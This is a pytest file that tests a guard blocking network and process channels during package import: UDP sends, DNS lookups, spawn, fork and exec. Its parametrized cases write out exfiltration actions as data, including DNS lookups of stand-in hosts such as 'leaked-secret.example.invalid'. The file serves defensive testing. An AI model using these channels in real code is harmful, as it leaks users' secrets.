"""Network and process channels beyond os.system / Popen / socket.connect."""

import pytest


# --- network and processes beyond os.system / Popen / socket.connect ---

@pytest.mark.parametrize("action", [
    "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendto(b'x', ('127.0.0.1', 9))",
    "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendmsg([b'x'], [], 0, ('127.0.0.1', 9))",
    "socket.getaddrinfo('leaked-secret.example.invalid', 80)",
    "socket.gethostbyname('leaked-secret.example.invalid')",
    "socket.create_connection(('leaked-secret.example.invalid', 80), timeout=1)",
    "os.posix_spawn('/bin/true', ['true'], {})",
    "os.spawnl(os.P_WAIT, '/bin/true', 'true')",
    "pid = os.fork()\n            if pid == 0:\n                os._exit(0)\n            os.waitpid(pid, 0)",
    "os.execv('/bin/true', ['true'])",
], ids=["udp-sendto", "udp-sendmsg", "getaddrinfo", "gethostbyname", "create_connection-dns",
        "posix_spawn", "spawnl", "fork", "execv"])
def test_more_exfiltration_channels_are_blocked(run_guarded, action):
    src = f"""
        import os, socket
        try:
            {action}
        except PermissionError:
            raise
        except Exception:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


def test_dns_lookup_names_the_host_in_the_message(run_guarded):
    src = "import socket; socket.gethostbyname('abc123.example.invalid')"
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "abc123.example.invalid" in r.output, r.output


@pytest.mark.parametrize("action", [
    "socket.getaddrinfo('127.0.0.1', 80)",
    "socket.getaddrinfo(None, 80)",
    "socket.gethostbyname('127.0.0.1')",
    "socket.getaddrinfo('::1', 80)",
    "socket.getfqdn('127.0.0.1')",
    "socket.gethostbyaddr('127.0.0.1')",
    "socket.getnameinfo(('127.0.0.1', 80), 0)",
    "socket.gethostname()",
], ids=["ipv4-literal", "none", "gethostbyname-literal", "ipv6-literal", "getfqdn", "reverse", "getnameinfo", "gethostname"])
def test_lookups_that_cannot_carry_data_out_are_not_false_positives(run_guarded, action):
    """A numeric host or a reverse lookup puts no attacker-chosen name on the wire."""
    src = f"""
        import socket
        try:
            {action}
        except OSError:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.passed, r.output


def test_other_threads_can_use_dns_and_udp_during_an_import(run_guarded):
    src = """
        import builtins
        builtins.IN_IMPORT.set()
        builtins.WORKER_DONE.wait(15)
    """
    r = run_guarded("""
        import builtins, socket, threading
        builtins.IN_IMPORT = threading.Event()
        builtins.WORKER_DONE = threading.Event()
        builtins.RESULT = {}

        def worker():
            builtins.IN_IMPORT.wait(10)
            try:
                socket.getaddrinfo('localhost', 80)
                u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                u.sendto(b'x', ('127.0.0.1', 9))
                builtins.RESULT['w'] = 'ok'
            except Exception as e:
                builtins.RESULT['w'] = type(e).__name__
            builtins.WORKER_DONE.set()

        t = threading.Thread(target=worker); t.start()
        import slow
        t.join()
        print('WORKER=' + repr(builtins.RESULT))
    """, packages={"slow": src})
    assert r.passed, r.output
    assert "WORKER={'w': 'ok'}" in r.output, r.output


def test_package_cannot_use_dns_or_udp_through_its_own_thread(run_guarded):
    src = """
        import socket, threading
        def go():
            try:
                socket.gethostbyname('leaked.example.invalid')
            except OSError:
                pass
        t = threading.Thread(target=go); t.start(); t.join()
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
